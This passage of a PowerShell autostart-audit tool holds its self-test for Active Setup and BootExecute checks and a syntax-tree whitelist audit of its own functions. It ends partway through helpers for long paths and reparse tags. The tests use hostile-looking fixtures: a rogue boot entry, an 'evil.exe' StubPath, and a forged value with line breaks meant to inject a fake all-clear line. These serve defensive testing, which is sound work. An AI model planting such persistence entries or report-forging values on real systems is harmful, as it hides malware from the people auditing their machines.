        @{ Key = '{O}'; Name = ''; Stub = 'C:\Windows\system32\unregmp2.exe /ShowWMP'; StubKind = 'String'; IsInstalled = '0' }) })
    T 'the summary line says how many lines are known, how many are only listed and how many are switched off -- never "none suspicious" over lines that say "not cleared"' ($a.Sev -eq 'OK' -and $a.Gap -eq 'OK' -and ($a.Lines -join "`n") -cmatch '(?m)^\[OK\] Active Setup: 4 StubPath command\(s\) graded, none raised -- 1 known to Windows, Edge or Chrome, 2 listed and not cleared \(the \[INFO\] lines above\), 1 switched off\.\z') ($a.Lines[-1])
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail, @{ Key = '{L}'; Name = ''; Stub = ('C:\W' + $DOTI + 'ndows\System32\ie4uinit.exe -UserConfig'); StubKind = 'String'; IsInstalled = '1' }) })
    T 'a report that prints a character by its number explains the notation once; one that prints none does not' (@($a.Lines | Where-Object { $_ -cmatch '^\[INFO\] A <U\+\.\.\.\.> in a line above is ONE character outside plain ASCII' }).Count -eq 1 -and @((ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail) })).Lines | Where-Object { $_ -cmatch 'outside plain ASCII' }).Count -eq 0) ($a.Lines -join ' | ')
    $a = Get-ActiveSetupReport -Roots @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot '' -SystemDrive ''
    T 'a fault inside the check on one entry is a WARNING on that entry, never a clean line and never no line' ($a.Sev -eq 'WARNING' -and @($a.Lines).Count -eq 1 -and $a.Lines[0] -cmatch "^\[WARNING\] Active Setup '\{A\} \(Windows Mail\)' StubPath could not be graded -- this check failed on it \(") ($a.Lines -join ' | ')
    # A fault that is the same on every PowerShell: a limit that is not a
    # number makes the comparison with it throw inside the grader.
    $savedMax = $script:MaxBootEntries
    try { $script:MaxBootEntries = 'not a number'; $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *', 'autocheck evilnat'); Kind = 'MultiString' } } }
    finally { $script:MaxBootEntries = $savedMax }
    T 'a fault inside the check on one boot value is a WARNING on that value, and no all-clear is said' ($b.Sev -eq 'WARNING' -and ($b.Lines -join "`n") -cmatch '(?m)^\[WARNING\] BootExecute entry list could not be graded -- this check failed on it \(' -and ($b.Lines -join ' ') -cnotmatch 'hold only') ($b.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @() })
    T 'no StubPath at all is said as such, never "[OK] ... 0 graded"' ($a.Sev -eq 'OK' -and @($a.Lines).Count -eq 1 -and $a.Lines[0] -cmatch '^\[INFO\] Active Setup: no StubPath command was found') ($a.Lines -join ' | ')
    $forged = "{F}`r`n[OK] Active Setup: 9 StubPath command(s) graded, none raised."
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @(@{ Key = $forged; Name = "n`nm"; Stub = "C:\ProgramData\Acme\evil.exe`n[OK] x"; StubKind = 'String'; IsInstalled = '1' }) })
    T 'a component key, name or StubPath holding a line break cannot write a report line of its own' (@($a.Lines | Where-Object { $_ -cmatch "[`r`n]" }).Count -eq 0 -and @($a.Lines | Where-Object { $_ -cmatch '^\[OK\]' }).Count -eq 0 -and $a.Sev -eq 'WARNING') ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @(@{ Key = '{K}'; Name = ''; Stub = ''; StubKind = 'Binary'; IsInstalled = '1' }) })
    T 'a StubPath that is not text is graded (a WARNING), never skipped as empty' ($a.Sev -eq 'WARNING' -and ($a.Lines -join ' ') -cmatch 'StubPath is not text') ($a.Lines -join ' | ')
    $lots = @(); foreach ($i in 1..520) { $lots += @{ Key = "{N$i}"; Name = ''; Stub = 'C:\Windows\System32\ie4uinit.exe -UserConfig'; StubKind = 'String'; IsInstalled = '1' } }
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); More = 30; Entries = $lots })
    $gradedLines = @($a.Lines | Where-Object { $_ -cmatch "^\[OK\] Active Setup '\{N\d+\}'" }).Count
    T 'more components than any Windows holds: exactly 512 are graded and the rest -- graded or not even opened -- is a raised gap, never an all-clear' ($gradedLines -eq 512 -and $a.Gap -eq 'WARNING' -and ($a.Lines -join ' ') -cmatch 'NOT performed for 38 component\(s\) under R1: only the first 512 StubPath commands were graded' -and ($a.Lines -join ' ') -cnotmatch 'none raised') ("graded lines: $gradedLines | " + (($a.Lines | Select-Object -Last 1) -join ' | '))

    # ---- the pure functions, proved from this file's own syntax tree ----
    # Reading is not a proof. A function that judges text from the registry
    # may use ONLY what is listed here: these commands, these types, these
    # methods, these operators. Anything else fails. It is a list of what is
    # allowed, never of what is forbidden: the third version listed the
    # commands that touch a file, and a review walked past that list 19 ways
    # (an alias, a command name built from two strings, a type reached
    # through a variable, a method called through .Invoke).
    $tk = $null; $perr = $null
    $ast = [System.Management.Automation.Language.Parser]::ParseFile($PSCommandPath, [ref]$tk, [ref]$perr)
    $L = 'System.Management.Automation.Language.'
    $pure = @('Get-AsciiFold', 'Test-Same', 'Test-InList', 'Test-Starts', 'Test-Ends', 'Get-IndexOf', 'Get-LastIndexOf', 'Test-SameName', 'Test-StartsName', 'Get-KnownArgs',
              'Get-CreateProcessTries', 'Join-WinPath', 'Get-WinLeaf', 'Get-CleanText', 'Get-NormalWinPath', 'Test-PlainName', 'Test-OpenablePath', 'Test-ImpossibleName', 'Get-MaxSev',
              'Get-OneLine', 'Get-FileFacts', 'Test-Present', 'Find-OnSearchPath', 'Get-PathWalk', 'Test-InSystemDir', 'Test-AdminOnlyPath', 'Test-StagingText', 'Get-FirstToken',
              'Test-MicrosoftSigner', 'Get-BuiltName', 'Get-CodePointNote', 'Test-AutochkEntry', 'Get-NativeImagePath', 'Get-BootEntryVerdict', 'Get-BootReport', 'Expand-StubText', 'Get-TryPath',
              'Get-SpaceTrimmedPath', 'Resolve-StubProgram', 'Get-ProgramClass', 'Get-ArgTokens', 'Get-UnaccountedArg', 'Get-UnaccountedVendorArg', 'Get-DllSpec', 'Get-StockArgAccount', 'Get-HandedFacts',
              'Get-PerUserRoots', 'Test-PerUserText', 'Get-StubGrade', 'Get-StubVerdict', 'Get-ActiveSetupReport', 'Get-TokenElevated', 'Test-OwnAppData', 'Get-RunReport', 'Get-NonPlainSwitch', 'Get-StartupReport', 'Get-PercentDecoded')
    # The doors: functions that touch the registry or the disk. They are
    # handed only what a pure function passed on.
    $live = @('Read-RegValueState', 'Get-RegKeyLastWrite', 'Get-WhenLine', 'Write-WhenCaveat', 'Write-Marker', 'Get-OpenPath', 'Get-LogicalPath', 'Get-LongPath',
              'Get-ReparseTag', 'Get-DriveKind', 'Read-ImageFacts', 'Get-ImageFacts', 'Read-ActiveSetupRoot', 'Get-SearchDirs', 'Get-KeyWhen', 'Read-RunValues',
              'Read-ShortcutLink', 'Read-UrlFile', 'Read-StartupItems', 'Read-ShellFolderValue', 'Invoke-NativeStartupPart')
    $okCommands = @('New-Object', 'Where-Object', 'ForEach-Object', 'Select-Object')
    $okNew = @('System.Collections.ArrayList', 'System.Collections.Generic.List[string]', 'System.Collections.Generic.List[object]')
    $okTypes = @('string', 'string[]', 'int', 'bool', 'char', 'uint32', 'regex', 'Math', 'Array', 'StringComparison', 'StringComparer', 'Environment', 'hashtable', 'scriptblock', 'object[]', 'void')
    $okTopTypes = $okTypes + @('CmdletBinding', 'switch', 'ValidateSet', 'System.Text.RegularExpressions.MatchEvaluator')
    $okMethods = @('Add', 'ToArray', 'RemoveAt', 'Contains', 'Substring', 'Replace', 'Trim', 'TrimEnd', 'TrimStart', 'Match', 'Matches', 'Min', 'Max', 'Sort',
                   'StartsWith', 'EndsWith', 'Equals', 'IndexOf', 'LastIndexOf', 'ExpandEnvironmentVariables', 'GetEnvironmentVariable', 'ToLowerInvariant')
    # A method that compares the way a dictionary does unless told otherwise
    # may be called only inside the function that tells it.
    $methodHome = @{ StartsWith = @('Test-Starts', 'Test-StartsName'); EndsWith = @('Test-Ends'); Equals = @('Test-Same', 'Test-InList', 'Test-SameName')
                     IndexOf = @('Get-IndexOf'); LastIndexOf = @('Get-LastIndexOf'); ToLowerInvariant = @('(lists)')
                     ExpandEnvironmentVariables = @('Expand-StubText'); GetEnvironmentVariable = @('Get-PerUserRoots') }
    $okStatic = @{ Ordinal = $pure; OrdinalIgnoreCase = @('Test-SameName', 'Test-StartsName') }
    # The only things a pure function may call through a variable.
    $injected = @{ 'Get-FileFacts' = @('Probe'); 'Test-OpenablePath' = @('DriveKind'); 'Find-OnSearchPath' = @('Which'); 'Get-PathWalk' = @('Attr', 'Tag', 'List'); 'Get-TokenElevated' = @('IsAdmin') }
    $okBinary = @('And', 'Or', 'Plus', 'Minus', 'Multiply', 'Divide', 'Rem', 'Format', 'Join', 'Is', 'IsNot', 'Band', 'Bor',
                  'Cmatch', 'Cnotmatch', 'Creplace', 'Csplit', 'Ieq', 'Ine', 'Ceq', 'Cne', 'Igt', 'Ige', 'Ilt', 'Ile')
    $okUnary = @('Not', 'Exclaim', 'Minus', 'PlusPlus', 'MinusMinus', 'PostfixPlusPlus', 'PostfixMinusMinus')
    # Words a pure function may compare with -eq: its own state words, never
    # text from the registry (that goes through Test-Same).
    $stateWords = @('OK', 'WARNING', 'CRITICAL', 'signed', 'unsigned', 'unverified', 'absent', 'dir', 'notlocal', 'reparse', 'unread', 'go', 'found', 'notfound', 'relative', 'none',
                    'nokey', 'unreadable', 'unplaced', 'scripthost', 'interpreter', 'vendor', 'ms-other', 'stock-inert', 'stock-rundll', 'stock-regsvr', 'stock-msi')
    $badVars = @('ExecutionContext', 'PSCmdlet', 'Host', 'MyInvocation', 'PSScriptRoot', 'PSCommandPath', 'PWD', 'HOME', 'Error', 'input', 'args', 'this', 'PSBoundParameters', 'PROFILE', 'PSHOME', 'ShellId')

    $selfIf = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -ceq '$SelfTest' }, $false))
    $selfStart = -1; $selfEnd = -1
    if ($selfIf.Count -eq 1) { $selfStart = $selfIf[0].Extent.StartOffset; $selfEnd = $selfIf[0].Extent.EndOffset }
    # Where a node sits: inside the self-test, inside one of the tool's own
    # functions (the outermost one), or in the lists above the self-test or
    # the live half below it. By position, from the functions' own extents.
    $fnSpans = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true) |
        Where-Object { $_.Extent.StartOffset -lt $selfStart -or $_.Extent.StartOffset -ge $selfEnd } | Sort-Object { $_.Extent.StartOffset })
    $spanStart = New-Object System.Collections.Generic.List[int]; $spanEnd = New-Object System.Collections.Generic.List[int]; $spanName = New-Object System.Collections.Generic.List[string]
    foreach ($fd in $fnSpans) {
        # A function inside another counts as the outer one.
        if ($spanEnd.Count -gt 0 -and $fd.Extent.StartOffset -lt $spanEnd[$spanEnd.Count - 1]) { continue }
        $spanStart.Add($fd.Extent.StartOffset); $spanEnd.Add($fd.Extent.EndOffset); $spanName.Add([string]$fd.Name)
    }
    function ZoneOf { param($Node)
        $o = $Node.Extent.StartOffset
        if ($o -ge $selfStart -and $o -lt $selfEnd) { return '(selftest)' }
        $i = $spanStart.BinarySearch($o)
        if ($i -lt 0) { $i = (-bnot $i) - 1 }
        if ($i -ge 0 -and $o -lt $spanEnd[$i]) { return $spanName[$i] }
        if ($o -lt $selfStart) { return '(lists)' }
        return '(main)'
    }
    function Checked { param([string]$Zone) return ($Zone -ceq '(lists)' -or $pure -ccontains $Zone) }
    # A regex pattern: no option group (a pattern that ignores case does it
    # by language rules) and, outside the two lists that only ever raise, no
    # class that means "any letter, digit or space of any script".
    function PatternFault { param([string]$Pattern, [bool]$AllowClasses)
        if ($Pattern -cmatch '\(\?[imnsx-]+[:)]') { return 'an option group' }
        if ($AllowClasses) { return '' }
        for ($i = 0; $i -lt $Pattern.Length - 1; $i++) {
            if ($Pattern[$i] -ceq [char]92) { if ('wWdDsSbB'.Contains([string]$Pattern[$i + 1])) { return ('\' + $Pattern[$i + 1]) }; $i++ }
        }
        return ''
    }
    function Unwrap { param($Node)
        $n = $Node
        while ($n -is [System.Management.Automation.Language.ParenExpressionAst] -and $n.Pipeline -is [System.Management.Automation.Language.PipelineAst] -and
               $n.Pipeline.PipelineElements.Count -eq 1 -and $n.Pipeline.PipelineElements[0] -is [System.Management.Automation.Language.CommandExpressionAst]) {
            $n = $n.Pipeline.PipelineElements[0].Expression
        }
        return $n
    }
    # Is this side of a comparison a number (or, for -eq, a constant that is
    # safe to compare with one)?
    function NumberLike { param($Node)
        $n = Unwrap $Node
        if ($n -is [System.Management.Automation.Language.ConstantExpressionAst] -and -not ($n -is [System.Management.Automation.Language.StringConstantExpressionAst])) { return $true }
        if ($n -is [System.Management.Automation.Language.MemberExpressionAst] -and -not ($n -is [System.Management.Automation.Language.InvokeMemberExpressionAst]) -and
            $n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst] -and @('Length', 'Count', 'Index') -ccontains $n.Member.Value) { return $true }
        if ($n -is [System.Management.Automation.Language.ConvertExpressionAst] -and @('int', 'uint32') -ccontains $n.Type.TypeName.FullName) { return $true }
        if ($n -is [System.Management.Automation.Language.VariableExpressionAst] -and $n.VariablePath.UserPath -cmatch '^script:Max[A-Za-z]+$') { return $true }
        if ($n -is [System.Management.Automation.Language.BinaryExpressionAst]) {
            if (@('Minus', 'Multiply', 'Divide', 'Rem', 'Band', 'Bor') -ccontains [string]$n.Operator) { return $true }
            if ([string]$n.Operator -ceq 'Plus') { return ((NumberLike $n.Left) -or (NumberLike $n.Right)) }
        }
        return $false
    }
    function EqSafe { param($Node, [string]$Op)
        $n = Unwrap $Node
        if (NumberLike $n) { return $true }
        if ($n -is [System.Management.Automation.Language.VariableExpressionAst] -and @('null', 'true', 'false') -ccontains $n.VariablePath.UserPath.ToLowerInvariant()) { return $true }
        if ($n -is [System.Management.Automation.Language.StringConstantExpressionAst] -and $stateWords -ccontains $n.Value) { return $true }
        # One character against one character, and only with the operator
        # that does not fold case.
        if ($n -is [System.Management.Automation.Language.ConvertExpressionAst] -and $n.Type.TypeName.FullName -ceq 'char' -and ($Op -ceq 'Ceq' -or $Op -ceq 'Cne')) { return $true }
        return $false
    }

    $viol = New-Object System.Collections.Generic.List[string]
    $seen = @{ commands = 0; types = 0; methods = 0; operators = 0; patterns = 0; injected = 0 }
    function Bad { param($Node, [string]$Zone, [string]$What) $viol.Add("$What in $Zone (line $($Node.Extent.StartLineNumber))") }

    # Every function outside the self-test is on exactly one of the two lists.
    $topFns = @($fnSpans | Where-Object { $spanStart.Contains($_.Extent.StartOffset) })
    $topNames = @($spanName.ToArray())
    $unlisted = @($topNames | Where-Object { -not ($pure -ccontains $_) -and -not ($live -ccontains $_) })
    $stale = @(($pure + $live) | Where-Object { -not ($topNames -ccontains $_) })
    $both = @($pure | Where-Object { $live -ccontains $_ })
    $twice = @($topNames | Group-Object | Where-Object { $_.Count -gt 1 } | ForEach-Object { $_.Name })
    T 'every function of this tool is on exactly one list: pure (judges text, touches nothing) or a door (touches the registry or the disk)' ($selfIf.Count -eq 1 -and @($perr).Count -eq 0 -and $unlisted.Count -eq 0 -and $stale.Count -eq 0 -and $both.Count -eq 0 -and $twice.Count -eq 0 -and $pure.Count -eq 57) ("unlisted: " + ($unlisted -join ',') + " | listed but not defined: " + ($stale -join ',') + " | on both: " + ($both -join ',') + " | defined twice: " + ($twice -join ','))
    # A pure function defined before the self-test block and a door defined
    # after it, except the pinned registry helpers the report needs.
    $misplaced = @($topFns | Where-Object { ($pure -ccontains $_.Name) -and $_.Extent.StartOffset -gt $selfStart } | ForEach-Object { $_.Name })
    T 'every pure function is defined above the self-test, so the self-test runs the code the audit runs' ($misplaced.Count -eq 0) ($misplaced -join ',')

    foreach ($n in $ast.FindAll({ param($x) $true }, $true)) {
        $z = ZoneOf $n
        if (-not (Checked $z)) { continue }
        $t = $n.GetType().Name
        if ($t -ceq 'CommandAst') {
            $seen.commands++
            if ($n.Redirections.Count) { Bad $n $z 'a redirection' }
            $op = [string]$n.InvocationOperator
            if ($op -cne 'Unknown') {
                $first = $n.CommandElements[0]
                $name = ''
                if ($first -is [System.Management.Automation.Language.VariableExpressionAst]) { $name = [string]$first.VariablePath.UserPath }
                if ($op -ceq 'Ampersand' -and $name.Length -gt 0 -and $injected.ContainsKey($z) -and $injected[$z] -ccontains $name) { $seen.injected++ }
                else { Bad $n $z ("a call through '" + $n.CommandElements[0].Extent.Text + "'") }
                continue
            }
            $cn = $n.GetCommandName()
            if ($null -eq $cn -or -not ($n.CommandElements[0] -is [System.Management.Automation.Language.StringConstantExpressionAst]) -or [string]$n.CommandElements[0].StringConstantType -cne 'BareWord') { Bad $n $z ("a command whose name is not written out: " + $n.CommandElements[0].Extent.Text); continue }
            if ($z -ceq '(lists)') { Bad $n $z "the command $cn"; continue }
            if ($pure -ccontains $cn) { continue }
            if (-not ($okCommands -ccontains $cn)) { Bad $n $z "the command $cn"; continue }
            if ($cn -ceq 'New-Object') {
                $arg = ''
                if ($n.CommandElements.Count -ge 2) { $arg = [string]$n.CommandElements[1].Extent.Text }
                if (-not ($okNew -ccontains $arg.Trim("'"))) { Bad $n $z "New-Object $arg" }
            }
            continue
        }
        if ($t -ceq 'TypeExpressionAst' -or $t -ceq 'TypeConstraintAst' -or $t -ceq 'AttributeAst') {
            $seen.types++
            $tn = [string]$n.TypeName.FullName
            $allowed = $okTypes; if ($z -ceq '(lists)') { $allowed = $okTopTypes }
            if (-not ($allowed -ccontains $tn)) { Bad $n $z "the type [$tn]" }
            continue
        }
        if ($t -ceq 'InvokeMemberExpressionAst') {
            $seen.methods++
            if (-not ($n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst])) { Bad $n $z ('a method whose name is not written out: ' + $n.Member.Extent.Text); continue }
            $m = [string]$n.Member.Value
            if (-not ($okMethods -ccontains $m)) { Bad $n $z "the method .$m()"; continue }
            $argc = 0; if ($null -ne $n.Arguments) { $argc = $n.Arguments.Count }
            if (@('Trim', 'TrimEnd', 'TrimStart') -ccontains $m -and $argc -eq 0) { Bad $n $z ".$m() with no characters named (it would trim every kind of space)" }
            if ($methodHome.ContainsKey($m) -and -not ($methodHome[$m] -ccontains $z)) {
                # The one-character forms compare by character code.
                $charArg = ($argc -ge 1 -and $n.Arguments[0] -is [System.Management.Automation.Language.ConvertExpressionAst] -and $n.Arguments[0].Type.TypeName.FullName -ceq 'char')
                if (-not ($charArg -and @('IndexOf', 'LastIndexOf') -ccontains $m)) { Bad $n $z ".$m() outside the function that makes it exact" }
            }
            continue
        }
        if ($t -ceq 'MemberExpressionAst') {
            if ($n.Static) {
                $m = ''
                if ($n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst]) { $m = [string]$n.Member.Value }
                if (-not ($okStatic.ContainsKey($m) -and $okStatic[$m] -ccontains $z)) { Bad $n $z ("the static member ::" + $n.Member.Extent.Text) }
            } elseif (-not ($n.Member -is [System.Management.Automation.Language.StringConstantExpressionAst])) { Bad $n $z ('a property whose name is not written out: ' + $n.Member.Extent.Text) }
            continue
        }
        if ($t -ceq 'BinaryExpressionAst') {
            $seen.operators++
            $op = [string]$n.Operator
            if (-not ($okBinary -ccontains $op)) { Bad $n $z ("the operator " + $n.ErrorPosition.Text + " (it compares by language rules, or is not on the list)"); continue }
            if (@('Ieq', 'Ine', 'Ceq', 'Cne') -ccontains $op -and -not ((EqSafe $n.Left $op) -or (EqSafe $n.Right $op))) { Bad $n $z ("'" + $n.Extent.Text + "': -eq on text (use Test-Same)") }
            if (@('Igt', 'Ige', 'Ilt', 'Ile') -ccontains $op -and -not ((NumberLike $n.Left) -or (NumberLike $n.Right))) { Bad $n $z ("'" + $n.Extent.Text + "': an ordering of text") }
            if (@('Cmatch', 'Cnotmatch', 'Creplace', 'Csplit') -ccontains $op) {
                $r = $n.Right
                if ($r -is [System.Management.Automation.Language.ArrayLiteralAst]) { $r = $r.Elements[0] }
                if ($r -is [System.Management.Automation.Language.StringConstantExpressionAst]) {
                    $seen.patterns++
                    $pf = PatternFault ([string]$r.Value) ($z -ceq 'Get-OneLine')
                    if ($pf.Length -gt 0) { Bad $n $z "a pattern with $pf" }
                }
            }
            continue
        }
        if ($t -ceq 'UnaryExpressionAst') { if (-not ($okUnary -ccontains [string]$n.TokenKind)) { Bad $n $z ("the operator " + [string]$n.TokenKind) }; continue }
        if ($t -ceq 'VariableExpressionAst') {
            $vp = $n.VariablePath
            if ($vp.IsDriveQualified -and [string]$vp.DriveName -cne 'env') { Bad $n $z ("the variable " + $n.Extent.Text) }
            elseif ($badVars -ccontains [string]$vp.UserPath) { Bad $n $z ("the variable " + $n.Extent.Text) }
            continue
        }
        if (@('SwitchStatementAst', 'TrapStatementAst', 'DataStatementAst', 'UsingExpressionAst', 'FileRedirectionAst', 'MergingRedirectionAst', 'DynamicKeywordStatementAst', 'ConfigurationDefinitionAst', 'TypeDefinitionAst', 'UsingStatementAst') -ccontains $t) { Bad $n $z $t; continue }
        # A pattern handed to [regex]:: by a variable is one of the lists,
        # checked below; one written out here is checked here.
        if ($t -ceq 'StringConstantExpressionAst' -and $z -ceq '(lists)') {
            $asg = $n.Parent
            while ($null -ne $asg -and -not ($asg -is [System.Management.Automation.Language.AssignmentStatementAst])) { $asg = $asg.Parent }
            if ($null -ne $asg -and $asg.Left.Extent.Text -cmatch '^\$script:(ToolContent|PowerShellContent|StagingRx|InterpreterRx|UserWritableWindowsRx|DeviceNameRx|Rx[A-Za-z]+)$') {
                $seen.patterns++
                $pf = PatternFault ([string]$n.Value) ($asg.Left.Extent.Text -cmatch 'ToolContent|PowerShellContent')
                if ($pf.Length -gt 0) { Bad $n $z ("a pattern with $pf in " + $asg.Left.Extent.Text) }
            }
        }
    }
    # [regex]::Match / Matches / Replace with a pattern written in place.
    foreach ($n in $ast.FindAll({ param($x) $x -is [System.Management.Automation.Language.InvokeMemberExpressionAst] -and $x.Static -and $x.Expression.Extent.Text -ceq '[regex]' }, $true)) {
        $z = ZoneOf $n
        if (-not (Checked $z)) { continue }
        if ($null -eq $n.Arguments -or $n.Arguments.Count -lt 2 -or $n.Arguments.Count -gt 3) { Bad $n $z 'a [regex] call with options'; continue }
        $pa = $n.Arguments[1]
        if ($pa -is [System.Management.Automation.Language.StringConstantExpressionAst]) {
            $seen.patterns++
            $pf = PatternFault ([string]$pa.Value) $false
            if ($pf.Length -gt 0) { Bad $n $z "a pattern with $pf" }
        }
    }
    T 'the pure functions use only the listed commands, types, methods and operators: no door to the disk but the injected probes, and no comparison by language rules (read from this file''s own syntax tree)' ($viol.Count -eq 0) (($viol | Select-Object -First 8) -join ' | ')
    T 'and the reading was not empty: it saw the commands, types, methods, operators, patterns and probe calls of those functions' ($seen.commands -gt 250 -and $seen.types -gt 300 -and $seen.methods -gt 150 -and $seen.operators -gt 400 -and $seen.patterns -gt 70 -and $seen.injected -eq 7) ("commands $($seen.commands), types $($seen.types), methods $($seen.methods), operators $($seen.operators), patterns $($seen.patterns), probe calls $($seen.injected)")

    # The doors are opened from named places only.
    $callers = @{}
    foreach ($c in $ast.FindAll({ param($x) $x -is [System.Management.Automation.Language.CommandAst] }, $true)) {
        $z = ZoneOf $c
        if ($z -ceq '(selftest)') { continue }
        $cn = [string]$c.GetCommandName()
        if ($cn.Length -eq 0) { $cn = [string]$c.CommandElements[0].Extent.Text }
        if (-not $callers.ContainsKey($cn)) { $callers[$cn] = New-Object System.Collections.Generic.List[string] }
        if (-not $callers[$cn].Contains($z)) { $callers[$cn].Add($z) }
    }
    $pins = @{ 'Read-ImageFacts' = @('Get-ImageFacts'); 'Get-ImageFacts' = @('(main)'); 'Get-LongPath' = @('Read-ImageFacts'); 'Get-ReparseTag' = @('(main)')
               'Get-RegKeyLastWrite' = @('Get-WhenLine'); 'Get-WhenLine' = @('Get-KeyWhen', '(main)'); 'Get-KeyWhen' = @('(main)')
               'Read-RegValueState' = @('(main)'); 'Read-ActiveSetupRoot' = @('(main)'); 'Get-DriveKind' = @('(main)'); 'Get-SearchDirs' = @('(main)'); 'Read-RunValues' = @('(main)')
               'Read-StartupItems' = @('(main)'); 'Read-ShortcutLink' = @('Read-StartupItems'); 'Read-UrlFile' = @('Read-StartupItems'); 'Read-ShellFolderValue' = @('(main)'); 'Invoke-NativeStartupPart' = @('(main)') }
    $pinFault = New-Object System.Collections.Generic.List[string]
    foreach ($k in @($pins.Keys)) {
        $have = @(); if ($callers.ContainsKey($k)) { $have = @($callers[$k].ToArray()) }
        if ($have.Count -eq 0) { $pinFault.Add("$k is never called") }
        foreach ($h in $have) { if (-not ($pins[$k] -ccontains $h)) { $pinFault.Add("$k is called from $h") } }
    }
    # The live half may run only these commands outside its functions: adding
    # a file command there has to change this list.
    $okMain = @('Read-RegValueState', 'Get-BootReport', 'Write-WhenCaveat', 'Get-WhenLine', 'Get-KeyWhen', 'Get-CleanText', 'Get-OpenPath', 'Write-Marker', 'Read-ActiveSetupRoot', 'Get-ActiveSetupReport',
                'Select-Object', 'Join-WinPath', 'Get-SearchDirs', 'Get-FileFacts', 'Get-ImageFacts', 'Get-DriveKind', 'New-Object', 'Get-NormalWinPath', 'Test-InList', 'Test-Same', 'Get-OneLine',
                'Get-ReparseTag', 'Test-Present', 'Get-AsciiFold', 'Where-Object', 'Get-TokenElevated', 'Read-RunValues', 'Get-RunReport', 'Read-StartupItems', 'Get-StartupReport', 'Read-ShellFolderValue', 'Invoke-NativeStartupPart')
    $mainBad = @($callers.Keys | Where-Object { $callers[$_].Contains('(main)') -and -not ($okMain -ccontains $_) })
    T 'the doors are opened from named places only: the file reader from the cached probe, the probe from the live half, and the live half runs no command that is not on its list' ($pinFault.Count -eq 0 -and $mainBad.Count -eq 0) ((@($pinFault.ToArray()) + @($mainBad | ForEach-Object { "main runs $_" })) -join ' | ')

    # Whose token: -Elevated left at -1 asks it.
    T 'with -Elevated left at -1 the token is asked: an administrator''s' ((Get-TokenElevated -1 { $true }) -eq $true) ''
    T 'with -Elevated left at -1 the token is asked: a standard user''s' ((Get-TokenElevated -1 { $false }) -eq $false) ''
    T 'a token that cannot be asked counts as an administrator''s, so a refused folder is a raised gap' ((Get-TokenElevated -1 { throw 'no token' }) -eq $true) ''
    T '-Elevated 1 and 0 are taken as given, whatever the token says' (((Get-TokenElevated 1 { $false }) -eq $true) -and ((Get-TokenElevated 0 { $true }) -eq $false)) ''

    $env:SystemRoot = $savedSR; $env:APPDATA = $savedAD; $env:DZ_BAS_LONG = $savedPV; $env:windir = $savedWD
    $env:PUBLIC = $savedPU; ${env:ProgramFiles(x86)} = $savedPF86; $env:USERPROFILE = $savedUP; $env:ProgramData = $savedPD
    if ($fails) { Write-Output "[FAIL] $fails boot_activesetup_check self-test expectation(s) unmet"; exit 1 }
    Write-Output "[OK] boot_activesetup_check self-test: Windows' own entries read clean on a pretend disk that says 'absent' by default, every hostile line is raised, and no path that is not a plain local file was opened.$cultureNote"
    exit 0
}

# ---- live readers --------------------------------------------------------
# Everything below that touches a file is reached only through Get-FileFacts
# (so only for a plain path on a local fixed drive) or is handed a path that
# has already been through it. -SelfTest pins who may call what.
# NOT CLOSED: a folder turned into a link between the walk and the read that
# follows it. Whoever can do that while the audit runs can still lead a read
# elsewhere; Windows offers no way to refuse links on the way to a file.

# A 32-bit PowerShell on a 64-bit Windows is shown SysWOW64 under the name
# System32; Sysnative is the real one. Strings only.
$script:wow64 = ([Environment]::Is64BitOperatingSystem -and -not [Environment]::Is64BitProcess)
$script:sys32Dir = Join-WinPath $env:SystemRoot 'System32'
$script:sysNative = Join-WinPath $env:SystemRoot 'Sysnative'
function Get-OpenPath {
    param([string]$Path)
    if ($script:wow64 -and $Path.StartsWith($script:sys32Dir + '\', [StringComparison]::OrdinalIgnoreCase)) { return ($script:sysNative + $Path.Substring($script:sys32Dir.Length)) }
    return $Path
}
function Get-LogicalPath {
    param([string]$Path)
    if ($script:wow64 -and $Path.StartsWith($script:sysNative + '\', [StringComparison]::OrdinalIgnoreCase)) { return ($script:sys32Dir + $Path.Substring($script:sysNative.Length)) }
    return $Path
}

# The path as the disk itself names it: every folder and the file under its
# long name. A short (8.3) name names the same file as its long form -- and a
# short name can be set to anything, with no '~' in it -- while the folder
# tests are by name. Any failure keeps the path as given, which can only make
# a verdict more cautious: a path SPELLED as an administrator-only folder is
# that folder (a short name cannot equal another entry's long name).
function Get-LongPath {
    param([string]$Path)
    try {
        if (-not ([System.Management.Automation.PSTypeName]'DozeSec.LongPath').Type) {
            Add-Type -ErrorAction Stop -Namespace DozeSec -Name LongPath -MemberDefinition @'
[DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
public static extern uint GetLongPathName(string lpszShortPath, System.Text.StringBuilder lpszLongPath, uint cchBuffer);
'@
        }
        $sb = New-Object System.Text.StringBuilder 1024
        $n = [DozeSec.LongPath]::GetLongPathName($Path, $sb, 1024)
        if ($n -gt 0 -and $n -lt 1024) { return $sb.ToString() }
    } catch {}
    return $Path
}

# Pinned shared copy (tools/lint_shared_copies.ps1): file_walk_check's.
function Get-ReparseTag {
    param([string]$Path)
    try {
        if (-not ('DozeSec.ReparseTag' -as [type])) {
            Add-Type -ErrorAction Stop -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
namespace DozeSec {
    public static class ReparseTag {
        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct WIN32_FIND_DATAW {
            public uint dwFileAttributes;
            public System.Runtime.InteropServices.ComTypes.FILETIME c, a, w;
